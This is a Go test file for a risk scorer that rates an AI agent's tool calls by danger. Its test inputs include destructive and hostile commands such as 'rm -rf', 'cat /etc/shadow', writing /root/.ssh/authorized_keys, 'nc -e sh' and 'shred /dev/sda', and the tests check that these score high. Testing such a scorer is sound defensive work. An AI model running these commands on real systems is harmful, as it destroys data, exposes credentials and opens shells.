package intercept

import (
	"encoding/json"
	"testing"
)

func TestScoreRisk(t *testing.T) {
	shell := func(cmd string) json.RawMessage {
		b, _ := json.Marshal(map[string]string{"command": cmd})
		return b
	}
	t.Run("a destructive command alone is high", func(t *testing.T) {
		r := ScoreRisk("Bash", shell("rm -rf /tmp/data"))
		if r.Level != "high" || r.Score < riskHighAt {
			t.Fatalf("rm -rf scored %d (%s), want high", r.Score, r.Level)
		}
		if len(r.Reasons) == 0 {
			t.Fatal("a high score must say why")
		}
	})
	t.Run("a benign command is low", func(t *testing.T) {
		r := ScoreRisk("Bash", shell("ls -la"))
		if r.Level != "low" || r.Score >= riskMediumAt {
			t.Fatalf("ls scored %d (%s), want low", r.Score, r.Level)
		}
	})
	t.Run("reads of secrets raise the score", func(t *testing.T) {
		r := ScoreRisk("Bash", shell("cat /etc/shadow"))
		if r.Level == "low" {
			t.Fatalf("reading /etc/shadow scored %d (%s), want at least medium", r.Score, r.Level)
		}
	})
	t.Run("a sensitive file write is high", func(t *testing.T) {
		in, _ := json.Marshal(map[string]string{"file_path": "/root/.ssh/authorized_keys"})
		r := ScoreRisk("Write", in)
		if r.Level != "high" {
			t.Fatalf("writing a key file scored %d (%s), want high", r.Score, r.Level)
		}
	})
	t.Run("malformed input floors at medium", func(t *testing.T) {
		r := ScoreRisk("Bash", json.RawMessage(`not json`))
		if r.Level != "medium" || r.Score != unknownBase {
			t.Fatalf("malformed input scored %d (%s), want medium %d", r.Score, r.Level, unknownBase)
		}
	})
	t.Run("unknown tools are never low", func(t *testing.T) {
		if r := ScoreRisk("mcp__some_tool", json.RawMessage(`{}`)); r.Level == "low" {
			t.Fatalf("an MCP tool scored %d (%s), want at least medium", r.Score, r.Level)
		}
	})
	t.Run("the score is capped at 100", func(t *testing.T) {
		r := ScoreRisk("Bash", shell("sudo rm -rf / ; cat /etc/shadow; nmap x; nc -e sh x; shred /dev/sda; echo x > f"))
		if r.Score > riskMax {
			t.Fatalf("score %d exceeds %d", r.Score, riskMax)
		}
	})
}
